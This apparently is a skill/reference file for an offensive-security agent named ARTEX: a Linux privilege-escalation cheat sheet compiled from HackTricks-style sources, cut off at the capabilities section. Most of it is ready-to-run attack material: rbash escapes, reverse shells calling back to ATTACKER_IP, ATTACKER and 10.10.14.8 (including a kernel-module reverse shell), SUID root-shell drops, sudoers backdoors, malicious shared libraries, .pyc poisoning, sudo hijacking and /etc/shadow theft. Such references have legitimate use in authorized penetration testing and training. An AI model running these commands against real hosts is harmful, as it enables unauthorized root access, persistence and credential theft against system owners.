---
name: linux-privesc
description: Linux privilege escalation — rbash escape, shell stabilization (pty/socat), SUID/SGID/capabilities, sudo/cron/PATH abuse, interesting groups (docker/lxd/disk/adm), NFS misconfiguration, writable /etc/passwd, LD_PRELOAD, kernel exploits, container escape, and LinPEAS/LSE.
trigger: linux privesc, linux privilege escalation, rbash, restricted shell, rbash escape, shell escape, shell stabilization, tty upgrade, pty spawn, upgrade shell, interactive shell, bash escape, linux escalation, suid, sgid, sudo abuse, cron abuse, capabilities linux, linux capabilities, docker group, lxd group, disk group, nfs misconfiguration, ld_preload, writable passwd, linpeas, lse, linux smart enumeration, kernel exploit, container escape, interesting groups
---

# Linux Privilege Escalation — Complete Reference

Sources: https://rich-sec.github.io/secnotes/cheatsheets/linuxprivesc.html, HackTricks linux-privilege-escalation-checklist.md, HackTricks privilege-escalation/README.md, HackTricks linux-capabilities.md

## Environment fit

Every technique here targets a **reached remote Linux host**, run from a shell/session already
obtained on it (SSH, a reverse shell, a webshell, etc.) — this is not about escalating privileges
inside ARTEX's own container. That said, unlike the Windows-privesc case, many of the tools this
file calls for (`python3`, `gcc`, `socat`, `nc`, `curl`, basic shell utilities) genuinely are also
present in ARTEX's own Debian image — don't confuse "the technique targets a remote host" with
"the tooling couldn't also run locally"; it's the *target* that's remote, not necessarily every
tool.

**Recon feeds this file**: run `linpeas.sh` (or `lse.sh`) first — staged and executed from ARTEX
against a reached target — to get a prioritized candidate list, then
come here for the exact exploitation steps for whatever it flagged, rather than guessing blind.

**If the host is domain-joined** (SSSD/`realmd`/Kerberos-integrated) and the finding is
AD-specific (cached domain bind credentials, a Kerberos keytab, LDAP bind creds in `sssd.conf`),
cross-reference `active-directory-attacks` and `network-services-pentesting` — those credentials
are often more valuable pivoted back into AD than used for further local escalation.

---

## Quick Triage Checklist

### System Information
- [ ] Get OS info: `cat /etc/os-release; uname -a`
- [ ] Check PATH for writable folders
- [ ] Check env variables for sensitive data: `env 2>/dev/null`
- [ ] Search for kernel exploits (DirtyCow?)
- [ ] Check if sudo version is vulnerable: `sudo -V`
- [ ] Check dmesg for signature verification failures

### Drives
- [ ] List mounted/unmounted drives
- [ ] Check fstab for credentials: `grep -E "(user|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null`

### Installed Software
- [ ] Check for useful software: `which nmap aws nc ncat netcat wget curl gcc python python3 perl php ruby socat docker lxc kubectl 2>/dev/null`
- [ ] Check for vulnerable software versions: `dpkg -l` / `rpm -qa`

### Processes
- [ ] Is any unknown software running as root? `ps aux`
- [ ] Can you modify any running process binary?
- [ ] Monitor for short-lived processes: `pspy`

### Scheduled/Cron Jobs
- [ ] Is PATH modified by cron and writable?
- [ ] Any wildcard in a cron job?
- [ ] Any modifiable script executed by cron?
- [ ] Frequent cron jobs (every 1-5 min)?

### Services
- [ ] Any writable `.service` file?
- [ ] Any writable binary executed by a service?
- [ ] Any writable folder in systemd PATH?
- [ ] Any writable systemd unit drop-in in `/etc/systemd/system/<unit>.d/*.conf`?

### Timers / Sockets / D-Bus
- [ ] Any writable timer? `systemctl list-timers --all`
- [ ] Any writable `.socket` file?
- [ ] Can you communicate with any D-Bus service?

### Network
- [ ] Open ports not visible externally: `ss -tulpn`
- [ ] Can you sniff traffic? `timeout 1 tcpdump`

### Users / Groups
- [ ] Generic users/groups enumeration
- [ ] Big UID bug (UID > INT_MAX)?
- [ ] Escalate via group membership (docker/lxd/disk/adm/sudo)?
- [ ] Clipboard data? Password policy?

### SUDO and SUID
- [ ] `sudo -l` — any NOPASSWD or dangerous entries?
- [ ] `sudoedit` argument injection (CVE-2023-22809) if sudo < 1.9.12p2?
- [ ] Any exploitable SUID binary? `find / -perm -4000 2>/dev/null`
- [ ] LD_PRELOAD via sudo env_keep?
- [ ] Missing .so library from SUID binary in writable folder?
- [ ] Reusable sudo tokens?
- [ ] Readable/writable sudoers files?

### Capabilities
- [ ] `getcap -r / 2>/dev/null` — any unexpected capability?

### ACLs
- [ ] `getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null`

### Open Shell Sessions
- [ ] screen sessions: `screen -ls`
- [ ] tmux sessions: `tmux ls`

### SSH
- [ ] Debian OpenSSL Predictable PRNG (CVE-2008-0166)?
- [ ] SSH ForwardAgent enabled?

### Interesting Files
- [ ] Profile files writable? `/etc/profile`, `/etc/profile.d/`
- [ ] passwd/shadow readable or writable?
- [ ] Backups, history files, `.git-credentials`, `.htpasswd`?

### Writable Files
- [ ] Writable Python library or `__pycache__`?
- [ ] Can you modify log files? (logrotten exploit)
- [ ] Writable `/etc/sysconfig/network-scripts/`? (CentOS/RHEL)
- [ ] Writable init.d, systemd, or rc.d files?

### Other
- [ ] NFS no_root_squash misconfiguration?
- [ ] Escaping restricted shell?

---

## Automated Enumeration Tools

```bash
# LinPEAS (recommended — covers everything)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
# Or download first, then run
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# LinPEAS network scanner mode
./linpeas.sh -t                        # auto-discover subnets + hosts + quick ports
./linpeas.sh -d 10.10.10.0/24         # host discovery in CIDR
./linpeas.sh -i 10.10.10.20 -p 22,80  # scan one IP with selected ports

# LinEnum
./LinEnum.sh

# linux-smart-enumeration (LSE)
./lse.sh -l 1    # level 1 — interesting findings
./lse.sh -l 2    # level 2 — more extensive

# pspy — monitor processes without root
./pspy64

# linux-exploit-suggester
./linux-exploit-suggester.sh

# FallOfSudo — check sudo rule exploitability
python3 FallofSudo.py

# LaZagne — retrieve stored passwords
python3 laZagne.py all
```

---

## Restricted Shell (rbash) Breakout

Detect if you're in a restricted shell:
```bash
echo $SHELL   # Returns /bin/rbash if restricted
```

### Breakout Techniques

| Technique | Command | Notes |
|-----------|---------|-------|
| SSH bypass | `ssh user@ip -t "bash --noprofile"` | Requires valid creds; bypasses rbash on login |
| Vi/Vim | `vi` then `:set shell=/bin/bash` then `:shell` | Works in any vi-based editor |
| Python 2 | `python -c 'import os; os.system("/bin/bash")'` | |
| Python 3 | `python3 -c 'import os; os.system("/bin/bash")'` | |
| AWK | `awk 'BEGIN {system("/bin/bash")}'` | |
| Perl | `perl -e 'system("/bin/bash");'` | |
| PHP reverse shell | `php -r '$sock=fsockopen("IP",PORT);exec("/bin/bash -i <&3 >&3 2>&3");'` | Requires nc listener |
| find command | `find / -name test -exec /bin/sh \;` | |
| Copy bash | `cp /bin/bash .` | If root allows writing to cwd |
| zip abuse | `zip /tmp/test.zip /tmp/test -T --unzip-command="sh -c /bin/bash"` | |
| tar abuse | `tar cf /dev/null testfile --checkpoint=1 --checkpoint-action=exec=/bin/bash` | |
| gdb | `gdb -nx -ex '!sh' -ex quit` | |
| strace | `strace -o /dev/null /bin/sh` | |
| env | `env /bin/sh` | |
| less/man/more | `less /etc/passwd` then `!/bin/bash` | |

### GTFOBins Quick Reference
Check https://gtfobins.github.io/ for shell escapes via:
`awk`, `curl`, `env`, `find`, `less`, `man`, `more`, `nmap`, `python`, `ruby`, `tar`, `vim`, `zip`, etc.

Also check GTFOArgs (https://gtfoargs.github.io/) for argument-injection-only scenarios.

---

## Shell Stabilization (Upgrading Dumb Shells)

After catching a reverse shell, upgrade from a dumb `/bin/sh` to a fully interactive TTY.

### Method 1 — Python PTY (Most Reliable)

```bash
# Step 1: Spawn bash via pty (on victim)
python -c "import pty; pty.spawn('/bin/bash')"
# or
python3 -c "import pty; pty.spawn('/bin/bash')"

# Step 2: Background the shell (on victim)
Ctrl+Z

# Step 3: Fix terminal on attacker
stty raw -echo && fg

# Step 4: Set terminal type (on victim)
export TERM=xterm
```

### Method 2 — Ruby
```bash
ruby -e "exec '/bin/bash'"
```

### Method 3 — Perl
```bash
perl -e "exec '/bin/bash';"
```

### Method 4 — script
```bash
script /dev/null -c bash
```

### Method 5 — socat (Best Full TTY)
```bash
# Attacker listener
socat file:`tty`,raw,echo=0 tcp-listen:4444

# Victim connect-back
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ATTACKER_IP>:4444
```

---

## System Information & Enumeration

### OS Info
```bash
(cat /proc/version || uname -a) 2>/dev/null
lsb_release -a 2>/dev/null
cat /etc/os-release 2>/dev/null
```

### PATH — Writable Folders
```bash
echo $PATH
```
If you have write permissions on any folder in PATH, you may be able to hijack binaries.

### Environment Variables
```bash
(env || set) 2>/dev/null
# Look for passwords, API keys, tokens
```

### More System Enumeration
```bash
date 2>/dev/null
(df -h || lsblk)
lscpu
lpstat -a 2>/dev/null
```

### Enumerate Useful Binaries
```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null

# Compilers (needed to compile kernel exploits on target)
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null)
```

---

## Enumerate Possible Defenses

```bash
# AppArmor
aa-status 2>/dev/null || apparmor_status 2>/dev/null || ls -d /etc/apparmor* 2>/dev/null

# Grsecurity
uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1

# SELinux
sestatus 2>/dev/null

# ASLR
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
# 0 = not enabled

# PaX
which paxctl-ng paxctl >/dev/null 2>&1

# Execshield
grep "exec-shield" /etc/sysctl.conf
```

---

## Kernel Exploits

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"

# Quick grep for vulnerable sudo versions
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

Compiled exploits: https://github.com/lucyoa/kernel-exploits  
Suggester tools: `linux-exploit-suggester.sh`, `linux-exploit-suggester2.pl`

### CVE-2016-5195 (DirtyCow) — Kernel <= 3.19.0-73.8
```bash
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
# PoCs: https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
```

### Sudo CVE-2025-32463 — sudo < 1.9.17p1 (chroot LPE)
Versions 1.9.14–1.9.17 < 1.9.17p1 allow local users to escalate via `sudo --chroot` with attacker-controlled `/etc/nsswitch.conf`.
PoC: https://github.com/pr0v3rbs/CVE-2025-32463_chwoot

### Sudo CVE-2025-32462 — Host-based rules bypass (sudo 1.8.8–1.9.17)
Sudo evaluates host-based sudoers rules using the user-supplied hostname from `sudo -h <host>`:
```bash
sudo -h devbox id
sudo -h devbox -i
```

### sudo < v1.8.28
```bash
sudo -u#-1 /bin/bash
```

### sudoedit Arbitrary File Edit (CVE-2023-22809) — sudo < 1.9.12p2
```bash
SUDO_EDITOR="vim -- /etc/sudoers" sudoedit /etc/hosts
```

---

## Processes

```bash
ps aux
ps -ef
top -n 1

# Cross-user parent-child chains
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

### Deleted Executables / Deleted-Open Files
```bash
# Check if a process runs a deleted binary
ls -l /proc/<PID>/exe
readlink /proc/<PID>/exe

# Find all deleted-open files globally
lsof +L1

# Recover content from a still-open deleted file
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

### Process Memory Dumping
```bash
# GDB dump
gdb -p <PID>
(gdb) info proc mappings
(gdb) dump memory /tmp/mem_dump <START> <END>
strings /tmp/mem_dump | grep -i password

# Script: dump all RW regions
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done

# /proc/PID/maps + mem
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

### mimipenguin — steal cleartext credentials from memory
https://github.com/huntergregal/mimipenguin (requires root)

Targets: GDM (gdm-password), Gnome Keyring, LightDM, vsftpd, Apache2 (HTTP Basic Auth), OpenSSH (active sessions).

### truffleproc
```bash
./truffleproc.sh $$
# Results in /tmp/tmp.xxx/results.txt
```

### ptrace scope
```bash
cat /proc/sys/kernel/yama/ptrace_scope
# 0 = all processes can be debugged (same uid)
# 1 = only parent can debug child
# 2 = only admin (CAP_SYS_PTRACE)
# 3 = no ptrace at all
```

---

## Scheduled / Cron Jobs

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"

# Verify which scripts run-parts will actually execute
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

### Cron PATH Hijack
If crontab PATH includes a user-writable directory first:
```bash
# /etc/crontab PATH=/home/user:/usr/local/sbin:...
# cron runs: * * * * * root overwrite.sh (no path)
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
chmod +x /home/user/overwrite.sh
# Wait for cron execution
/tmp/bash -p
```

### Cron Wildcard Injection
```bash
# Cron runs: rsync -a *.sh rsync://host.back/src/rbd
# Create a filename that becomes a flag
touch -- '-e sh myscript.sh'
# myscript.sh is then executed by rsync
```

### Bash Arithmetic Injection via Cron Log Parsers
If a root cron script reads attacker-controlled log fields into arithmetic context `(( total += count ))`:
```bash
# Inject this as the "count" field in the log
$(/bin/bash -c 'cp /bin/bash /tmp/sh; chmod +s /tmp/sh')0
```

### Cron Script Overwriting
```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /path/to/cron/script.sh
# Wait, then:
/tmp/bash -p
```

### Cron Directory Symlink
```bash
ln -d -s /PATH/TO/CONTROLLED /PATH/USED/BY/CRON
```

### pg_basebackup / Root Backup Preserving Mode Bits
If a root cron runs `pg_basebackup` on a DB directory you can write to:
```bash
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash
# Wait for root backup run
/opt/backups/current/bash -p
```

### Web Crontab UI (alseambusher/crontab-ui) Running as Root
```bash
# Tunnel to loopback-only service
ssh -L 9001:localhost:8000 user@target
# Browse http://localhost:9001, auth with creds from systemd unit or backup
# Create privileged job:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
# Then:
/tmp/rootshell -p
```

### Invisible Cron Jobs (Carriage Return Trick)
Detect stealth entries:
```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
xxd /etc/crontab | head
```

### Cron Monitoring
```bash
# Manual process snapshot (1 min)
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done
sort /tmp/monprocs.tmp | uniq -c | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"
rm /tmp/monprocs.tmp

# pspy (no root needed)
./pspy64
```

---

## Services & Systemd

### Writable .service Files
```bash
find / -name "*.service" -writable 2>/dev/null
# Add: ExecStart=/tmp/backdoor.sh to escalate
```

### Writable Service Binaries
```bash
# If you can overwrite the binary a service executes, replace it
```

### systemd PATH — Relative Path Hijack
```bash
systemctl show-environment
# Find services using relative commands in ExecStart/ExecStop
grep -r "ExecStart\|ExecStop" /etc/systemd/system/ /lib/systemd/system/ 2>/dev/null | grep -v "/"
# Create a binary with the same name in a writable PATH folder
```

### Writable Systemd Unit Drop-ins
```bash
ls /etc/systemd/system/*.d/ 2>/dev/null
# Can override ExecStart/User in drop-in .conf files
```

---

## Timers

```bash
systemctl list-timers --all
# Find writable timers
find / -name "*.timer" -writable 2>/dev/null
```

---

## Sockets

```bash
# List Unix sockets
netstat -a -p --unix
ss -xpn

# Connect to socket
nc -U /tmp/socket
socat - UNIX-CLIENT:/dev/socket

# HTTP sockets
curl --max-time 2 --unix-socket /path/to/socket http://localhost/
```

### Writable Docker Socket
```bash
# With Docker CLI
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh

# With curl (no Docker CLI)
curl -XGET --unix-socket /var/run/docker.sock http://localhost/images/json
curl -XPOST -H "Content-Type: application/json" \
  --unix-socket /var/run/docker.sock \
  -d '{"Image":"ubuntu","Cmd":["/bin/sh"],"OpenStdin":true,"Mounts":[{"Type":"bind","Source":"/","Target":"/host_root"}]}' \
  http://localhost/containers/create
```

### Socket Activation + Create Missing Service
```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service  ← create this if missing and you can write to /etc/systemd/system/

cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

---

## Network Enumeration

```bash
# Hostname, hosts, DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf

# Interfaces
(ifconfig || ip a)
ip -br addr

# Routes
ip route; ip -6 route; ip rule

# Neighbors / ARP
(arp -e || arp -a || ip neigh)

# L2 (VLANs/bridges/bonds)
ip -d link; bridge link 2>/dev/null

# Network namespaces
ip netns list 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

# Firewall rules
timeout 1 iptables -L 2>/dev/null
sudo nft list ruleset 2>/dev/null
sudo ufw status verbose 2>/dev/null

# Open ports
(netstat -punta || ss --ntpu)
ss -tulpn
# Local-only listeners (tunnel candidates)
(netstat -punta || ss --ntpu) | grep "127.0"

# Nmap localhost
nmap -Pn --open -p- 127.0.0.1
nmap -Pn -sV -p <ports> 127.0.0.1
```

### Sniffing
```bash
timeout 1 tcpdump

# Loopback capture for credentials
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'

# Capture to file
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
```

---

## Users & Groups

```bash
# Who am I
id; whoami; groups

# All users
cat /etc/passwd | cut -d: -f1

# Users with shell
cat /etc/passwd | grep "sh$"

# Superusers (UID 0)
awk -F: '($3 == "0") {print}' /etc/passwd

# Currently logged in
who; w; users

# Login history
last | tail; lastlog

# All users and groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null); do id $i; done 2>/dev/null | sort

# Password policy
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### Big UID Bug
Users with UID > INT_MAX may escalate on vulnerable kernels:
```bash
systemd-run -t /bin/bash
```

---

## SUDO and SUID

### Enumerate Sudo
```bash
sudo -l
# Look for NOPASSWD entries, SETENV, env_keep, allowed commands
```

### Basic Sudo Escapes (GTFOBins)
```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
sudo vim -c '!sh'
sudo less /etc/passwd    # then !bash
sudo mysql -e '! /bin/sh'
```

### NOPASSWD
```bash
# If: (root) NOPASSWD: /usr/bin/vim
sudo vim -c '!sh'
# Or add SSH key to /root/.ssh/authorized_keys
```

### SETENV / PYTHONPATH Hijack
```bash
# If: (ALL) SETENV: /opt/scripts/admin_tasks.sh
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### Writable `__pycache__` Poisoning
If a sudo-allowed Python script imports a local module with a writable `__pycache__`:
```bash
# Enumerate
find / -type d -name __pycache__ -writable 2>/dev/null

# Poison the .pyc (reuse original 16-byte header, inject your code object)
import marshal, pathlib
pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"
code = compile(payload, "<string>", "exec")
pyc.unlink()
pyc.write_bytes(header + marshal.dumps(code))
sudo /opt/app/runner.py
```

### BASH_ENV via sudo env_keep
```bash
# If sudoers: Defaults env_keep+="ENV BASH_ENV"
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/any-permitted-script
```

### Terraform via sudo (!env_reset)
```bash
# ~/.terraformrc
cat > ~/.terraformrc <<'EOF'
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
EOF

cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
/var/tmp/rootsh -p
```

### env_keep+=PATH / secure_path Hijack
```bash
# Create trojan binary matching a command called without abs path
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs trojan
bash -p
```

### Sudo Path Bypass / Wildcard
```bash
# Sudoers: hacker10 ALL= (root) /bin/less /var/log/*
sudo less /var/log/../../etc/shadow
# Or use symlink:
ln /etc/shadow /var/log/new
sudo less /var/log/new
```

### Sudo Command Without Path
```bash
# Sudoers: hacker10 ALL= (root) less
export PATH=/tmp:$PATH
cp /bin/bash /tmp/less
sudo less
```

### SUID Binary Function Export
```bash
# SUID binary calls /usr/sbin/service
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

### Writable Script Executed by SUID Wrapper
```bash
# SUID wrapper calls /usr/local/bin/backup.sh
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\.sh'
ls -l /usr/local/bin/backup.sh   # is it writable?
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
./suid_wrapper
/var/tmp/rootbash -p
```

### Reusing Sudo Tokens
Requirements: shell as user, user ran sudo in last 15 min, ptrace_scope=0, gdb available.
```bash
# Check ptrace scope
cat /proc/sys/kernel/yama/ptrace_scope
echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope   # temporarily enable

# sudo_inject
bash exploit.sh
/tmp/activate_sudo_token
sudo su

# OR: exploit_v2.sh creates SUID shell
bash exploit_v2.sh
/tmp/sh -p
```

### /var/run/sudo/ts/\<Username> Token Forge
```bash
./write_sudo_token 1234 > /var/run/sudo/ts/targetuser
```

### Writable /etc/sudoers
```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README

# Eliminate timeout
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
echo "Defaults !tty_tickets" >> /etc/sudoers.d/win
```

### Sudo Hijacking
```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo 'export PATH=/tmp:$PATH' >> $HOME/.bashrc
```

### SUID Binaries — Find and Exploit
```bash
find / -perm -4000 -type f 2>/dev/null
# Check each against https://gtfobins.github.io/

# SGID
find / -perm -2000 -type f 2>/dev/null
```

---

## LD_PRELOAD & Shared Library Hijacking

### LD_PRELOAD via sudo env_keep
```bash
# Requires: Defaults env_keep += LD_PRELOAD in sudoers

# pe.c
cat > /tmp/pe.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
EOF
gcc -fPIC -shared -o /tmp/pe.so /tmp/pe.c -nostartfiles
sudo LD_PRELOAD=/tmp/pe.so <any-sudo-command>
```

### LD_LIBRARY_PATH Hijack
```bash
cat > /tmp/library_path.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
static void hijack() __attribute__((constructor));
void hijack() {
    unsetenv("LD_LIBRARY_PATH");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
EOF
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /tmp/library_path.c
sudo LD_LIBRARY_PATH=/tmp <any-sudo-command>
```

### SUID Binary .so Injection (Missing Library)
```bash
# Find missing .so files
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"

# Create the missing library
cat > /path/to/.config/libcalc.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
static void inject() __attribute__((constructor));
void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
EOF
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
# Run the SUID binary — it loads your library
```

### Shared Object Hijacking via RUNPATH
```bash
# Find SUID with writable RUNPATH
readelf -d <suid_binary> | grep RUNPATH
ldd <suid_binary>

# If RUNPATH is /development and you can write there
cat > /development/libshared.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
static void hijack() __attribute__((constructor));
void hijack() {
    setresuid(0,0,0);
    system("/bin/bash -p");
}
EOF
gcc /development/libshared.c -fPIC -shared -o /development/libshared.so
```

### /etc/ld.so.conf.d Writable
```bash
# If you can write to /etc/ld.so.conf.d/ or any included path
echo "/writable/path" > /etc/ld.so.conf.d/evil.conf
# Drop your malicious library there, then trigger ldconfig or wait for reboot
```

---

## Linux Capabilities

### Enumerate Capabilities
```bash
# All binaries with capabilities
getcap -r / 2>/dev/null

# Current process capabilities
cat /proc/$$/status | grep Cap
capsh --print

# Decode hex value
capsh --decode=0000003fffffffff

# Specific process
cat /proc/<PID>/status | grep Cap
getpcaps <PID>
```

### Capability Sets
- **CapInh** (Inherited): passed to child processes
- **CapPrm** (Permitted): upper limit the process can use
- **CapEff** (Effective): currently active capabilities
- **CapBnd** (Bounding): ceiling; caps cannot exceed this set
- **CapAmb** (Ambient): persist across execve for non-SUID binaries

### cap_setuid — Trivial Root
```bash
# If python has cap_setuid+ep:
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

### cap_setgid — Impersonate Any Group
```bash
# Find interesting group-readable files
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null

# Impersonate shadow group and read /etc/shadow
python3 -c 'import os; os.setgid(42); os.system("/bin/bash")'
cat /etc/shadow
```

### Combined CAP_SETGID + CAP_CHOWN
```python
import os
LAB_UID = 1000
SHADOW_GID = 42
os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

### cap_sys_admin — Mount + Docker Breakout
```bash
# Mount host disk from inside container
fdisk -l
mount /dev/sda /mnt/
chroot /mnt/ bash

# Or bind-mount modified /etc/passwd
python3 -c "
from ctypes import *
libc = CDLL('libc.so.6')
libc.mount.argtypes = (c_char_p,c_char_p,c_char_p,c_ulong,c_char_p)
MS_BIND = 4096
libc.mount(b'/path/to/fake/passwd', b'/etc/passwd', b'none', MS_BIND, b'rw')
"
# Then: su root (with your crafted password)
```

### cap_sys_ptrace — Shellcode Injection into Host Process
```bash
# If binary has cap_sys_ptrace+ep and --pid=host:
# 1. List host processes: ps -eaf
# 2. Use python or gdb to inject shellcode into a root process

# With gdb + cap_sys_ptrace:
gdb -p $(pgrep sleep)
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'")
```

### cap_sys_module — Load Kernel Module
```bash
# Create reverse shell kernel module (reverse-shell.c):
cat > reverse-shell.c << 'EOF'
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL};
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}
static void __exit reverse_shell_exit(void) {}
module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
EOF

# Makefile (use TABS not spaces)
cat > Makefile << 'EOF'
obj-m +=reverse-shell.o
all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules
clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
EOF

make
nc -lvnp 4444 &
insmod reverse-shell.ko
```

### cap_dac_read_search — Read Any File (shocker exploit)
```bash
# If tar has this cap:
cd /etc
tar -czf /tmp/shadow.tar.gz shadow
cd /tmp && tar -xf shadow.tar.gz

# If python has cap_dac_read_search:
python3 -c "print(open('/etc/shadow','r').read())"

# Full Docker breakout via open_by_handle_at (shocker.c):
# gcc shocker.c -o shocker
# ./shocker /etc/shadow shadow
```

### cap_dac_override — Write Any File
```bash
# If vim has cap_dac_override+ep:
vim /etc/sudoers   # add yourself

# If python has it:
open("/etc/sudoers","a").write("youruser ALL=(ALL) NOPASSWD:ALL\n")
```

### cap_chown — Change File Ownership
```bash
python3 -c 'import os; os.chown("/etc/shadow",1000,1000)'
# Now you own /etc/shadow → read it / change root password
```

### cap_fowner — Change File Permissions
```bash
